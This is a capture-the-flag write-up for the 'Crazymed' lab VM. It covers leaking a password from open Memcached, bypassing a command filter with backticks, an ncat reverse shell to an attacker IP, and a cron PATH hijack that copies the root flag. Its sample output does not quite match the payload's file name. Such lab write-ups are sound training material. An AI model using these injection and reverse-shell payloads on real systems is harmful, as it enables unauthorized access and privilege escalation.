# Crazymed — CTF Writeup

## Overview

| Item | Value |
|---|---|
| Target IP | `172.20.10.4` |
| OS | Debian 11 (Bullseye) |
| Attacker IP | `172.20.10.5` |
| Foothold user | `brad` (uid 1000) |
| User flag | `f70a9801673220fb56f42cf9d5ddc28b` |
| Root flag | `b9b38d9533ca00072eff46338bf21b43` |

**Attack chain (TL;DR):**
`nmap` → exposed **Memcached** leaks password → connect to **custom TCP service on 4444** → restricted "system command" shell → command-injection bypass with backticks → `ncat` reverse shell as `brad` → read `/opt/check_VM` → **PATH hijack via world-writable `/usr/local/bin` + typo `eccho` in a root-run cron** → overwrite `mcookie` → root flag.

---

## 1. Recon

`netdiscover` found the target on the local network:

```
172.20.10.4   08:00:27:d3:35:74   PCS Systemtechnik (VirtualBox)
```

Full port scan:

```bash
nmap -sV -sC -p- -T4 --min-rate 5000 172.20.10.4
```

Open ports:

| Port | Service | Notes |
|---|---|---|
| 22 | OpenSSH 8.4p1 | Debian 11 |
| 80 | Apache 2.4.54 | "Crazymed Bootstrap Template" |
| 4444 | custom | interactive "medical research laboratory" login |
| 11211 | Memcached 1.6.9 | **unauthenticated** |

---

## 2. Memcached leaks the password

Memcached had no auth and was actively being written to (`cmd_set 2416`). Dumping keys revealed interesting entries:

```bash
nc 172.20.10.4 11211
stats items        # show slab 1
stats cachedump 1 0
```

```
ITEM domain          [8 b; 0 s]
ITEM server          [9 b; 0 s]
ITEM log             [18 b; 0 s]
ITEM conf_location   [21 b; 0 s]
```

Retrieving the `log` key:

```
get log
VALUE log 0 18
password: cr4zyM3d
END
```

The password for the service on port 4444 is **`cr4zyM3d`**.

---

## 3. Port 4444 — restricted "System command" shell

Connecting:

```bash
nc 172.20.10.4 4444
```

Banner:

```
Welcome to the Crazymed medical research laboratory.
All our tests are performed on human volunteers for a fee.

Password: cr4zyM3d
Access granted.

Type "?" for help.
System command:
```

Basic commands work:

```
System command: id
uid=1000(brad) gid=1000(brad) groups=1000(brad),24(cdrom),25(floppy),...

System command: echo `cat /etc/passwd`
root:x:0:0:root:/root:/bin/bash
...
brad:x:1000:1000:brad,,,:/home/brad:/bin/bash
memcache:x:107:115:Memcached,,,:/nonexistent:/bin/false
```

### Filter bypass

The service has a naive command-injection filter. Plain separators and some payloads are blocked:

```
System command: echo |id
Attack detected.

System command: echo ; id
Attack detected.

System command: echo `which nc`
/usr/bin/nc
```

Backticks + `echo` pass the filter, so command substitution is our vector.

First attempt with `python3` pty payload was blocked (too many special chars). A simpler `ncat` payload worked:

```
System command: echo `ncat 172.20.10.5 4444 -e /bin/bash`
```

Attacker side:

```bash
nc -lvnp 4444
```

Got a shell as `brad`:

```
id
uid=1000(brad) gid=1000(brad) groups=1000(brad),24(cdrom),25(floppy),29(audio),...
```

Tty upgrade:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
```

---

## 4. Privilege escalation — PATH hijack via `/opt/check_VM`

### 4.1. Enumerating the script

`brad` can read but not execute `/opt/check_VM`:

```
brad@crazymed:/opt$ ls -la
-rwxr-xr-- 1 root root  434 Nov  1  2022 check_VM

brad@crazymed:/opt$ ./check_VM
bash: ./check_VM: Permission denied
```

Contents:

```bash
#! /bin/bash

#users flags
flags=(/root/root.txt /home/brad/user.txt)
for x in "${flags[@]}"
do
if [[ ! -f $x ]] ; then
echo "$x doesn't exist"
mcookie > $x
chmod 700 $x
fi
done

chown -R www-data:www-data /var/www/html

#bash_history => /dev/null
home=$(cat /etc/passwd |grep bash |awk -F: '{print $6}')

for x in $home
do
ln -sf /dev/null $x/.bash_history ; eccho "All's fine !"
done

find /var/log -name "*.log*" -exec rm -f {} +
```

**Red flags:**

1. **All commands are invoked without absolute paths** — `chown`, `mcookie`, `chmod`, `ln`, `cat`, `grep`, `awk`, `find`, `rm`, `eccho`.
2. **`eccho` is a typo** — the binary does not exist anywhere on the system, so the loop will execute *anything* named `eccho` sitting in `PATH`.
3. The script runs **as root** (cron), so any hijacked binary is root-executed.

### 4.2. Finding how it's invoked

`/etc/crontab` had:

```
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
```

And crucially:

```
brad@crazymed:/opt$ ls -la /usr/local/bin
drwx-xrwx  2 root root  4096 Oct 31  2022 .
```

**`/usr/local/bin` is world-writable and is first in cron's `PATH`.**

That is the whole escalation: drop a script named after a typo'd command, wait for cron, execute as root.

### 4.3. Exploit — hijack `mcookie`

`mcookie` is called early (`mcookie > $x`) for both flags, so the hijacked binary fires *before* `eccho`, and it's also simpler than `chown` (no re-exec needed if the payload is just a `cp`; here we re-exec the original to not break the script, though it doesn't matter in the end).

```bash
cat > /usr/local/bin/mcookie <<'EOF'
#!/bin/bash
cp /root/root.txt /tmp/root.flag4 2>/dev/null
chmod 666 /tmp/root.flag4 2>/dev/null
/usr/bin/mcookie "$@"
EOF
chmod +x /usr/local/bin/mcookie
```

Wait for the cron tick (≤ 1 min) and watch `/tmp`:

```
Every 5.0s: ls -la /tmp/*.flag* 2>/dev/nu...
-rw-rw-rw- 1 root root 33 Dec 29 04:40 /tmp/root.flag
-rw-rw-rw- 1 root root 33 Dec 29 04:40 /tmp/user.flag
---
b9b38d9533ca00072eff46338bf21b43
f70a9801673220fb56f42cf9d5ddc28b
```

### Flags

- **User flag:** `f70a9801673220fb56f42cf9d5ddc28b`
- **Root flag:** `b9b38d9533ca00072eff46338bf21b43`

---

## 5. Lessons / Takeaways

- **Memcached without auth is a leaky service** — always dump keys, it may store credentials.
- Custom "filtered" services often only block a *whitelist* of metacharacters; backticks via `echo` bypassed outright.
- **PATH hijacking** lives or dies on the *typo*: `eccho` does not exist, so it's a guaranteed hit. Even with no typo, `chown`/`mcookie`/`rm` in a root cron are equally hijackable if `PATH` starts with a writable directory.
- `ls -la` on each component of the cron `PATH` should be the *first* step when you spot a root-run shell script.

## 6. Command history (verification)

```bash
# 1. Recon
nmap -sV -sC -p- -T4 --min-rate 5000 172.20.10.4
nc 172.20.10.4 11211
#   stats cachedump 1 0
#   get log  ->  password: cr4zyM3d

# 2. Foothold
nc 172.20.10.4 4444        # login: cr4zyM3d
#   System command: echo `ncat 172.20.10.5 4444 -e /bin/bash`
nc -lvnp 4444
python3 -c 'import pty;pty.spawn("/bin/bash")'

# 3. Privesc
cat /opt/check_VM
ls -la /usr/local/bin
cat > /usr/local/bin/mcookie <<'EOF'
#!/bin/bash
cp /root/root.txt /tmp/root.flag4 2>/dev/null
chmod 666 /tmp/root.flag4 2>/dev/null
/usr/bin/mcookie "$@"
EOF
chmod +x /usr/local/bin/mcookie
watch -n 5 'ls -la /tmp/*.flag*; echo ---; cat /tmp/root.flag4'
#   -> root flag + user flag
```